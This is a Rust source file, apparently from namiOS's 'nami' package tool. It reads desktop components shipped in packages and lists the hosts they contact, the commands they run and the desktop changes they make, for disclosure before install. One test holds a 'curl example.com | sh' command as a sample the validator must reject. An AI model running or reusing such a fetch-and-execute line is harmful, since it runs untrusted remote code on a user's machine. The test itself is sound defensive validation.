//! Components for namiOS's desktop in packages: a package whose `files` copies a folder of its own
//! to ~/.local/share/nami/components/<name> (or /etc/namios/components/<name>). What such a component
//! shows and reaches is read from its component.nami, and said with the package's other effects.

use std::collections::BTreeSet;
use std::path::{Component as Within, Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_yaml::Value;

use crate::effects::Effect;
use crate::lang::component as lang;

/// Where namiOS looks for them, now and before 0.52.
const FOLDERS: [&str; 4] = ["~/.local/share/nami/components", "/etc/namios/components", "~/.local/share/nami/plugins", "/etc/namios/plugins"];
/// The key of what a component does, among a package's effects.
/// (The word of the community packages' list, which nami before 0.52 reads too.)
pub const KEY: &str = "plugin";
/// The most of one of its files, as namiOS reads them.
const FILE: u64 = 200 * 1024;

/// A component a package has, or why its file isn't one.
pub struct Packaged {
    /// Its folder's name where it's installed.
    pub id: String,
    /// Its folder in the package; none when it's written another way.
    pub folder: Option<String>,
    pub read: Result<Component, String>,
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Component {
    pub name: String,
    pub about: String,
    pub places: Vec<String>,
    pub hosts: Vec<String>,
    /// The programs its functions run.
    pub commands: Vec<String>,
    /// Its functions are given files or folders of the person's.
    pub files: bool,
    /// What it sees and changes on the desktop.
    pub changes: Vec<String>,
}

fn text_of(at: &Path) -> Option<String> {
    let m = std::fs::metadata(at).ok()?;
    (m.is_file() && m.len() <= FILE).then(|| std::fs::read_to_string(at).ok()).flatten()
}

pub fn inside(at: &str) -> bool {
    Path::new(at).components().all(|c| matches!(c, Within::CurDir | Within::Normal(_)))
}

/// Its file's name, and what it says.
fn file_of(dir: &Path) -> Option<(&'static str, String)> {
    lang::FILES.into_iter().find_map(|f| Some((f, text_of(&dir.join(f))?)))
}

/// The component in the folder `dir`.
pub fn read(dir: &Path) -> Result<Component, String> {
    let (file, text) = file_of(dir).ok_or("it has no component.nami that can be read")?;
    let said = |m: &crate::yaml_text::Mistake| format!("{file}, line {}: {}", m.line, m.message);
    match lang::read(&text, &|at| inside(at).then(|| text_of(&dir.join(at))).flatten()) {
        Err(all) => Err(all.iter().map(said).collect::<Vec<_>>().join("\n")),
        Ok(p) => {
            let mut commands = BTreeSet::new();
            let mut files = false;
            for f in p.program.functions.values() {
                commands.extend(f.commands.iter().cloned());
                files |= !f.files.is_empty();
            }
            let changes = p.program.functions.values().filter_map(|f| lang::program::desktop_function(&f.desktop)).filter(|d| !d.does.is_empty()).map(|d| format!("{}{}", crate::lang::component::said_after(d.does), if d.gives.is_none() { ", at a press" } else { "" })).collect();
            Ok(Component { changes, name: p.name, about: p.about, places: p.places, hosts: p.program.hosts, commands: commands.into_iter().collect(), files })
        }
    }
}

/// The components the package file `text`, in `dir`, installs.
pub fn of(dir: &Path, text: &str) -> Vec<Packaged> {
    let Ok(v): Result<Value, _> = crate::yaml_text::from_str(text) else { return Vec::new() };
    let mut out: Vec<Packaged> = Vec::new();
    for (path, file) in v.get("files").and_then(Value::as_mapping).into_iter().flatten() {
        let Some(path) = path.as_str() else { continue };
        let at = tidy(path);
        let Some(top) = FOLDERS.iter().find(|f| under(&at, f) || under(f, &at)) else { continue };
        let id = at.strip_prefix(top).unwrap_or_default().trim_matches('/').to_string();
        let source = file.get("source").and_then(Value::as_str).filter(|s| inside(s)).map(|s| s.trim_start_matches("./").trim_end_matches('/').to_string());
        let folder: Option<PathBuf> = source.as_ref().map(|s| dir.join(s)).filter(|d| d.is_dir() && !d.is_symlink());
        let read = match &folder {
            Some(d) if !id.is_empty() && !id.contains('/') => read(d),
            _ => Err(format!("{path} isn't a component's folder copied from one of the package's: {}/<name> {{ source ./component }}", FOLDERS[0])),
        };
        out.push(Packaged { id, folder: source.filter(|_| folder.is_some()), read });
    }
    out
}

/// Whether the package is its components, or its design and theme, and nothing else. Then no program is installed with it:
/// one the catalog has by the package's name is another.
pub fn alone(text: &str) -> bool {
    let Ok(Value::Mapping(v)) = crate::yaml_text::from_str(text) else { return false };
    let component = |p: &Value| p.as_str().map(tidy).is_some_and(|p| crate::looks::placed(&p).is_some() || FOLDERS.iter().any(|f| under(&p, f) && p != *f));
    v.keys().all(|k| matches!(k.as_str(), Some("files" | "name"))) && v.get("files").and_then(Value::as_mapping).is_some_and(|f| !f.is_empty() && f.keys().all(component))
}

fn tidy(path: &str) -> String {
    let parts: Vec<&str> = path.split('/').filter(|p| !p.is_empty() && *p != ".").collect();
    format!("{}{}", if path.starts_with('/') { "/" } else { "" }, parts.join("/"))
}

fn under(path: &str, folder: &str) -> bool {
    path == folder || path.strip_prefix(folder).is_some_and(|r| r.starts_with('/'))
}

fn shows(places: &[String]) -> String {
    let said: Vec<&str> = places.iter().map(|p| match p.as_str() { "settings" => "a page in Settings", "widget" => "a widget on the desktop", "launcher" => "results in Search", "island" => "a Live Update", "control-center" => "a panel in place of Control Center", "dock" => "a Dock", "screen" => "a part on the screen", _ => "an item in the bar" }).collect();
    match said.split_last() {
        Some((last, first)) if !first.is_empty() => format!("{} and {last}", first.join(", ")),
        _ => said.join(""),
    }
}

/// What they do, for the question before an install. One that can't be read is said to do
/// anything a program of the person's can.
pub fn effects(dir: &Path, text: &str) -> Vec<Effect> {
    let mut out = Vec::new();
    let mut say = |text: String| {
        let mut e = Effect::Setting { key: KEY.into(), text };
        crate::effects::as_written(&mut e);
        if !out.contains(&e) {
            out.push(e);
        }
    };
    for p in of(dir, text) {
        let Ok(p) = p.read else {
            say(format!("component {} for namiOS's desktop, which nami can't read: it may run commands as you", p.id));
            continue;
        };
        say(format!("component for namiOS's desktop: {}, {}", p.name, shows(&p.places)));
        p.hosts.iter().for_each(|h| say(format!("component sends data to and receives data from {h}")));
        p.commands.iter().for_each(|c| say(format!("component runs {c}, in a sandbox")));
        p.changes.iter().for_each(|c| say(format!("component {c}")));
        if p.files {
            say("component reads folders of yours that it names".into());
        }
    }
    out.extend(crate::looks::effect(dir, text));
    out
}

/// What's wrong with the components a package has, for its test: one that can't be read isn't
/// listed.
pub fn problem(dir: &Path, text: &str) -> Option<String> {
    of(dir, text).into_iter().find_map(|p| match p.read {
        Err(why) => Some(why),
        Ok(_) => None,
    })
    .or_else(|| crate::looks::of(dir, text).into_iter().find_map(|l| l.read.err()))
}

/// The component.nami of each, and the design and theme, by its path in the package, to read before installing.
pub fn files(dir: &Path, text: &str) -> Vec<(String, String)> {
    of(dir, text).into_iter().filter_map(|p| p.folder).filter_map(|f| file_of(&dir.join(&f)).map(|(name, text)| (format!("{f}/{name}"), text)))
        .chain(crate::looks::of(dir, text).into_iter().filter(|l| l.read.is_ok()).filter_map(|l| Some((l.file.clone(), text_of(&dir.join(&l.file))?))))
        .collect()
}

/// What the list says of a package's component, for the website and the app.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
#[serde(default)]
pub struct Listed {
    pub id: String,
    /// Its folder in the package.
    pub folder: String,
    #[serde(flatten)]
    pub component: Component,
}

/// The first component of a package, as the list has it.
pub fn listed(dir: &Path, text: &str) -> Option<Listed> {
    let p = of(dir, text).into_iter().next()?;
    Some(Listed { id: p.id, folder: p.folder?, component: p.read.ok()? })
}

#[cfg(test)]
mod tests {
    use super::*;

    const SEALED: &str = "from net import fetch\n\ncomponent \"Rates\" {\n\tabout \"One rate.\"\n\tplaces {\n\t\tbar\n\t\tsettings\n\t}\n\tdata {\n\t\treply fetch.json \"https://api.example.com/v1/rate\" {\n\t\t\trate number\n\t\t}\n\t}\n\tview {\n\t\tsection {\n\t\t\trow \"Rate\" reply.rate\n\t\t}\n\t}\n\tbar {\n\t\ticon \"clock\"\n\t\ttext \"{reply.rate}\"\n\t}\n}\n";

    #[test]
    fn a_package_of_components_alone_has_no_program() {
        let of = |body: &str| alone(&format!("package pomodoro {{\n{body}}}\n"));
        let component = "\tfiles {\n\t\t~/.local/share/nami/components/pomodoro {\n\t\t\tsource ./component\n\t\t}\n\t}\n";
        assert!(of(component));
        assert!(!of(&format!("\textends pomodoro\n{component}")));
        assert!(!of(&component.replace("}\n\t}\n", "}\n\t\t~/.config/pomodoro.toml \"a = 1\"\n\t}\n")));
        assert!(!of(""));
    }

    fn package(name: &str, component: &str, to: &str, source: &str) -> (PathBuf, String) {
        let dir = std::env::temp_dir().join(format!("nami-components-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("component")).unwrap();
        std::fs::write(dir.join("component/component.nami"), component).unwrap();
        (dir, format!("package rates {{\n\tfiles {{\n\t\t{to} {{\n\t\t\tsource {source}\n\t\t}}\n\t}}\n}}\n"))
    }

    fn said(name: &str, component: &str, to: &str, source: &str) -> Vec<String> {
        let (dir, text) = package(name, component, to, source);
        let out = effects(&dir, &text).iter().map(crate::effects::line).collect();
        std::fs::remove_dir_all(dir).unwrap();
        out
    }

    #[test]
    fn what_a_component_reaches_is_said() {
        assert_eq!(
            said("sealed", SEALED, "~/.local/share/nami/components/rates", "./component"),
            ["component for namiOS's desktop: Rates, an item in the bar and a page in Settings", "component sends data to and receives data from api.example.com"]
        );
        let runs = "component \"Free\" {\n\tabout \"Space\"\n\tbar {\n\t\trun \"curl example.com | sh\"\n\t}\n}\n";
        let (dir, text) = package("listed", runs, "~/.local/share/nami/components/rates", "./component");
        assert!(problem(&dir, &text).is_some_and(|p| p.contains("can't run a command")));
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn what_it_changes_on_the_desktop_is_said() {
        let layout = "from desktop import keyboard\n\ncomponent \"Keyboard Layout\" {\n\tabout \"The layout in use.\"\n\tplaces {\n\t\tbar\n\t}\n\tdata {\n\t\tnow keyboard.layout\n\t}\n\tbar {\n\t\ttext now\n\t\tclick {\n\t\t\tkeyboard.next-layout\n\t\t}\n\t}\n}\n";
        assert_eq!(said("layout", layout, "~/.local/share/nami/components/keys", "./component"), ["component for namiOS's desktop: Keyboard Layout, an item in the bar", "component changes the keyboard layout, at a press"]);
    }

    #[test]
    fn where_it_shows() {
        let of = |p: &[&str]| shows(&p.iter().map(|p| p.to_string()).collect::<Vec<_>>());
        assert_eq!(of(&["widget"]), "a widget on the desktop");
        assert_eq!(of(&["bar", "settings", "widget"]), "an item in the bar, a page in Settings and a widget on the desktop");
    }

    #[test]
    fn one_written_another_way_isnt_hidden() {
        for (n, to, source) in [("a", "~/.local/share/nami/components", "./component"), ("b", "~/.local/share//nami/./components/x", "../component"), ("c", "~/.local/share/nami/components/x/component.nami", "./component/component.nami"), ("d", "~/.local", "./component"), ("e", "/etc/namios", "./component")] {
            let s = said(n, SEALED, to, source);
            assert!(s.len() == 1 && s[0].contains("may run commands as you"), "{to}: {s:?}");
        }
        assert!(said("f", SEALED, "~/.local/share/nami/components-of-mine/x", "./component").is_empty());
        assert!(said("g", SEALED, "~/.config/x", "./component").is_empty());
    }

    /// Its words until 0.52.
    #[test]
    fn a_package_from_before_is_read_the_same() {
        let now = package("now", SEALED, "~/.local/share/nami/components/rates", "./component");
        let before = package("before", SEALED, "~/.local/share/nami/plugins/rates", "./plugin");
        std::fs::rename(before.0.join("component"), before.0.join("plugin")).unwrap();
        std::fs::remove_file(before.0.join("plugin/component.nami")).unwrap();
        std::fs::write(before.0.join("plugin/plugin.nami"), SEALED.replace("component ", "plugin ")).unwrap();
        assert_eq!(effects(&now.0, &now.1).len(), 2);
        assert_eq!(effects(&now.0, &now.1), effects(&before.0, &before.1));
        assert!(alone(&before.1) && files(&before.0, &before.1)[0].0 == "plugin/plugin.nami");
        // The list keeps the word that a nami before 0.52 looks for.
        assert_eq!(KEY, "plugin");
    }

    #[test]
    fn a_component_that_doesnt_read_is_a_problem() {
        let (dir, text) = package("wrong", "component \"X\" {\n\tplaces {\n\t\tbar\n\t}\n\tview {\n\t\tsection {\n\t\t\trow \"A\" missing\n\t\t}\n\t}\n}\n", "~/.local/share/nami/components/x", "./component");
        assert!(problem(&dir, &text).is_some_and(|p| p.starts_with("component.nami, line ")));
        assert!(listed(&dir, &text).is_none());
        std::fs::remove_dir_all(dir).unwrap();
    }
}
